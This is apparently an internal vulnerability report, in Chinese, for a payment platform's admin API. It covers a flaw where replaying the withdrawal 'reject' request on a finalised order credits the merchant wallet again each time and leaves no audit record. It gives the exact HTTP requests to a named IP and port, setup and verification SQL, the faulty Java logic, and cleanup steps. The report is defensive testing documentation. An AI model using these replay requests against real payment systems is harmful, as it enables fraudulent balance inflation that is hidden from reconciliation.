# NB-Pay /new-pay-admin 提现审核 review=2 重放 → 重复退款

## 0. 一句话
`MerchantWithdrawServiceImpl.review`：先 select 单据 → `updateById(id)` 写 review=3/status=2（SQL 无 `review=1` 状态前置条件）
→ 拒绝分支无条件退还 `account_change` 到 `merchant_wallet_info.wallet_balance`，且不写 `account_change_record`。
同一张单可被反复「拒绝」，每次退一次钱。

## 1. 前置
- 8891/tcp 可达，context path `/new-pay-admin`
- 具备提现审核权限的会话：`Authorization: <admin JWT>`（super-admin 或带 withdraw 审核权限的角色）
- 一张待审提现单（推荐自造合成单，避免动真实资金）：
```sql
INSERT INTO merchant_wallet_info(wallet_id, merchant_id, wallet_balance, ...) VALUES('i_uniq_w1', '<自控商户>', 10.00, ...);
INSERT INTO merchant_withdraw_info(id, order_number, merchant_id, wallet_id, withdraw_amount, withdraw_fee,
                                   account_change, before_account_change, review, status, state)
VALUES('<单id>', 'TXB<唯一串>', '<自控商户>', 'i_uniq_w1', 1.00, 0.00, 1.00, 10.00, 1, 0, 0);
```
（review=1 待审、status=0、state=0；account_change=1.00 即拒绝时要退回商户钱包的钱）

## 2. 基线
```sql
SELECT wallet_balance FROM merchant_wallet_info WHERE wallet_id='i_uniq_w1';            -- 10.00
SELECT COUNT(*) FROM account_change_record WHERE order_number='TXB<唯一串>';            -- 0
```

## 3. 第一次拒绝
```http
POST /new-pay-admin/api/withdraw/v1/review HTTP/1.1
Host: 34.92.225.127:8891
Content-Type: application/json
Authorization: <admin JWT>

{"userId":"<adminUserId>","id":"<单id>","orderNumber":"TXB<唯一串>","review":2,"remark":"reject#1"}
```
回显：`HTTP/1.1 200  {"code":200,"msg":"成功！","data":null}`

```sql
SELECT review,status FROM merchant_withdraw_info WHERE id='<单id>';   -- 3, 2
SELECT wallet_balance FROM merchant_wallet_info WHERE wallet_id='i_uniq_w1'; -- 10.00 → 11.00
```

## 4. 间隔 3.5s 原样重发（单据已是最终态）
```http
POST /new-pay-admin/api/withdraw/v1/review HTTP/1.1
Host: 34.92.225.127:8891
Content-Type: application/json
Authorization: <admin JWT>

{"userId":"<adminUserId>","id":"<单id>","orderNumber":"TXB<唯一串>","review":2,"remark":"reject#2"}
```
回显：`HTTP/1.1 200  {"code":200,"msg":"成功！","data":null}`  ← 已终态仍然成功

```sql
SELECT wallet_balance FROM merchant_wallet_info WHERE wallet_id='i_uniq_w1'; -- 11.00 → 12.00
SELECT * FROM account_change_record WHERE order_number='TXB<唯一串>';        -- 0 行（无流水）
```

## 5. 判据（缺一不算）
1. 第二次请求对 `review=3/status=2` 的单据仍返回 `code:200`（无状态校验/幂等锁）
2. `wallet_balance` 每次 +`account_change`（重复结算）
3. `account_change_record` 始终 0 行（审计断链，事后无法对账）
4. 对照：同接口 `review=1`（同意）对同一合成单回 `{"code":7021,"msg":"商户提现审核失败！"}`

## 6. 根因
```java
// MerchantWithdrawServiceImpl.review(...)
MerchantWithdrawInfo info = mapper.selectById(id);      // 不校验 review==1
if (review == 2) {                                       // 拒绝
    info.setReview(3); info.setStatus(2);
    mapper.updateById(info);                             // 主键更新，无 review=1 条件（非乐观锁）
    // 无条件退款
    deductionBalance(walletId, walletBalance + info.getAccountChange());  // 加款
    // 未写 account_change_record
}
```

## 7. 风险
- 任意持审核权限者可对同一单无限次「拒绝」→ 商户钱包余额无上限虚增，且无流水痕迹，正常对账看不出来
- 与「提现申请 withdrawAmount 负值」（同源码 MerchantWithdrawInfoServiceImpl，见 kb: nb-pay-商户后台提现申请负值金额使钱包余额反增）叠加时，等于零成本造钱
- 若真实单参与，还会影响真实商户资金状态，测试务必用合成单

## 8. 复原清单
1. `DELETE FROM merchant_withdraw_info WHERE id='<单id>'`
2. `DELETE FROM merchant_wallet_info WHERE wallet_id='i_uniq_w1'`
3. 删除本轮新增的 `account_change_record`（若有）
4. 若借用真实管理员会话，不修改口令，测试结束即丢弃 token